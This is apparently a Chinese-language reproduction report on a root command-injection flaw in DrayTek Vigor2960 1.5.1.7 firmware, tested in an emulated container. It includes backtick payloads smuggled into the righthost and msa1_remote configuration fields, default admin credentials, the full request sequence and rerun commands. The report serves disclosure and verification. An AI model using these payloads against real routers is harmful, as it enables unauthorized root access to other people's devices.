# VULN-ipsecpolicy-ucishow-eval —— DrayTek Vigor2960 1.5.1.7 `set_table` 的 `options[]` 值零过滤 → `/etc/init.d/ipsec_policy` 的 `eval \`uci show ...\`` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table`（handler vaddr 0x26aa0）；`options[]` 值经 0x15664 → `uci_set`（0xa2c0）零过滤写入
- 触发机理：同一请求随后 `/bin/config_apply ipsec_policy` → `/etc/init.d/ipsec_policy` 的 `apply()` → `tunnel_add`，其中第 259 / 261 行是
  `eval \`uci show $UCI_CONFIG.$name | eval sed ... \`` / `eval \`uci show ipsec_msa.$name | eval sed ... \``；
  `uci show` **对值不做任何引号/转义**（连 `"`/`$` 都不转义），输出被 `eval` 重新解析，值里的反引号开启命令替换 → 以 root 执行
- 可观察现象（纯 HTTP，管理员会话）：
  - 对照 1：`ipsec_policy` add `righthost=1.2.3.4` → `status 0`，无 marker
  - 对照 2：`ipsec_msa` add `msa1_remote=10.88.0.0/24` + `ipsec_policy` add 同名 section → `status 0`，无 marker
  - 上下文：触发 payload 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, ...}}`
  - 触发 1（第 259 行）：`ipsec_policy` add `righthost=\`id>/tmp/<m1>\`` → `status 0`，容器内 `/tmp/<m1>` = `uid=0(root) gid=0(root)`
  - 触发 2（第 261 行）：`ipsec_msa` add `msa1_remote=\`id>/tmp/<m2>\`` + `ipsec_policy` add 同名 section → `status 0`，`/tmp/<m2>` = `uid=0(root) gid=0(root)`
  - 存储值：`uci get ipsec_policy.<n>.righthost` / `uci get ipsec_msa.<n>.msa1_remote` 原样返回反引号 payload
- 证据（本目录）：
  - `evidence/VULN-ipsecpolicy-ucishow-eval.pcap` —— 139 帧真实 dumpcap 抓包（sha256 `958a38f89fcce33c5d27197f2fb7eb66179f85daf0e82ef051cef4f7de8f0f32`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ipsecpolicy-ucishow-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（出厂默认口令 `admin/admin`，仅本地仿真环境使用）；无会话返回 `status -10`
- `ipsec_policy` / `ipsec_msa` 出厂为空配置；`set_table` 一次 add 请求即可触发同一请求的 `config_apply`
- 第 261 行的链路需要先有 `ipsec_msa.<name>`（与 `ipsec_policy.<name>` 同名）——PoC 用两次 `set_table` add 完成（先 `ipsec_msa`，再 `ipsec_policy`）
- 需要 `docker exec` 读回 marker（固件 chroot 的 `/tmp` = 容器 `/fw/tmp`）
- 触发值只跑 `id`（重定向进 marker），未做破坏性操作
- 明确规定不覆盖：真机；第 999 行 `tunnel_del` 的 `eval \`uci show ipsec_msa...\``（需 `state=enable` 再 delete，hunt 阶段已验证，本次 PoC 未包含）；`ipsec_policy`/`ipsec_msa` 的其它 `eval`/`ipcalc` 行未逐一动态测试

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/config` → `/etc/persistence/config`
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；`config_apply` 缺 daemon 只会打印错误（`/bin/config_apply: ... Syntax error` 等噪声），不影响 eval

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-ipsecpolicy-ucishow-eval.py --target http://127.0.0.1:18096 \
  --cve VULN-ipsecpolicy-ucishow-eval --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-ipsecpolicy-ucishow-eval.py --target http://127.0.0.1:18096`。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。PoC 每次运行用 nonce 派生 section 名与 marker 名，可重复执行。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ipsecpolicy-ucishow-eval.pcap`，139 帧，sha256 `958a38f89fcce33c5d27197f2fb7eb66179f85daf0e82ef051cef4f7de8f0f32`
- 本次运行 nonce：`RV-e7bec98e83fe6463cb4514fc`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:15:54Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:08:30Z`，stopped_at=`2026-12-22T04:08:50Z`，tag=`rv-VULN-ipsecpolicy-ucishow-eval-1797912510-2502332`
- 复核：`capinfos evidence/VULN-ipsecpolicy-ucishow-eval.pcap`；`grep -a 'RV-e7bec98e83fe6463cb4514fc' evidence/VULN-ipsecpolicy-ucishow-eval.pcap`
- 逐流摘要（共 9 个 POST / 9 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 22 | `action=login`（`admin/admin` 的 base64） | 26 | 200 `admin` + `SESSION_ID_VIGOR` |
| 37 | `set_table` add `ipsec_policy.rv4iRVe7bec98e_c`（ipsec-rule）`state=disable, righthost=1.2.3.4`（对照 1） | 43 | 200 `status 0` |
| 53 | `set_table` add `ipsec_msa.rv4iRVe7bec98e_mc`（ipsec-msa）`msa1_remote=10.88.0.0/24`（对照 2 前置） | 57 | 200 `status 0` |
| 67 | `set_table` add `ipsec_policy.rv4iRVe7bec98e_mc` `state=disable, righthost=1.2.3.4`（对照 2） | 73 | 200 `status 0` |
| 83 | `set_table` add `ipsec_policy.rv4iRVe7bec98e_a` `righthost=\`id>/tmp/rv4ip259_RVe7bec98e\``，**无**会话（上下文） | 87 | 200 `status -10` |
| 97 | 同 payload 带会话 `table=rv4iRVe7bec98e_1`（**触发，第 259 行**） | 103 | 200 `status 0` |
| 113 | `set_table` add `ipsec_msa.rv4iRVe7bec98e_m` `msa1_remote=\`id>/tmp/rv4msa261_RVe7bec98e\``（触发 2 前置，context） | 119 | 200 `status 0` |
| 127 | `set_table` add `ipsec_policy.rv4iRVe7bec98e_m` `state=disable, righthost=1.2.3.6`（**触发，第 261 行**） | 135 | 200 `status 0` |

### 5.2 关键响应 / 容器观测

- 帧 97→103 后：`/fw/tmp/rv4ip259_RVe7bec98e` = `uid=0(root) gid=0(root)\n`（24 字节）
- 帧 127→135 后：`/fw/tmp/rv4msa261_RVe7bec98e` = `uid=0(root) gid=0(root)\n`（24 字节）
- 对照 1（帧 37）与对照 2（帧 53/67）后两个 marker 都**不存在**
- 无会话上下文（帧 83→87）：`{"response": {"status": -10,...}}`，未写入、无 marker
- 存储值原样：`chroot /fw /sbin/uci get ipsec_policy.rv4iRVe7bec98e_1.righthost` → `` `id>/tmp/rv4ip259_RVe7bec98e` ``；`... ipsec_msa.rv4iRVe7bec98e_m.msa1_remote` → `` `id>/tmp/rv4msa261_RVe7bec98e` ``
- 每次请求都带 `X-Repro-Nonce: RV-e7bec98e83fe6463cb4514fc`，该值同时出现在 marker 路径里

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `SESSION_ID_VIGOR` | 200 `admin` |
| 对照 1 | `ipsec_policy` add `righthost=1.2.3.4` | `status 0`，无 marker | 200 `status 0`，无 marker |
| 对照 2 | `ipsec_msa` 良性 + `ipsec_policy` add | `status 0`，无 marker | 200 `status 0`，无 marker |
| 上下文 | 触发 payload 无 Cookie | `status -10`，无 marker | 200 `status -10` |
| 触发 1（259） | `ipsec_policy` add `righthost=\`id>/tmp/<m1>\`` | marker=root | 200 `status 0`，marker `uid=0(root) gid=0(root)` |
| 触发 2（261） | `ipsec_msa` add `msa1_remote=\`id>/tmp/<m2>\`` + `ipsec_policy` add 同名 | marker=root | 200 `status 0`，marker `uid=0(root) gid=0(root)` |
| 存储 | `uci get` 两处 payload | 原样返回 | 原样返回 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- 只动态验证了 `tunnel_add` 第 259 / 261 行；第 999 行 `tunnel_del` 的同构 `eval \`uci show ipsec_msa...\`` 需 `state=enable` 后再 delete（hunt 阶段验证过），**本次 PoC 未包含**；`ipsec_policy` 其它 `eval` / `ipcalc` 行未逐一动态测试
- 触发用的 `state=disable`（不进入 whack/nslookup 分支），未验证 `state=enable` 的完整路径
- 注入只执行 `id`（写 marker），未做持久化/横向利用
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt9/hunt/findings/VULN-ipsecpolicy-ucishow-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` handler 0x26aa0、options 分支 0x15664 → `uci_set` 0xa2c0、hook 0x17758（`/bin/config_apply`）；rootfs 脚本 `/etc/init.d/ipsec_policy` `tunnel_add` 第 259 / 261 行（另 `tunnel_del` 第 999 行）
- 同一根因的其它 sink：`VULN-settable-opts-mshow-eval`（`eval $(uci mshow ...)`）、`VULN-settable-opts-sed-eval`（`eval sed`）
- 相关历史公告（不同版本）：CVE-2026-129452、CVE-2026-113389（Vigor2960 1.5.1.6 `set_table`，NVD 称 1.5.1.7 修复）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
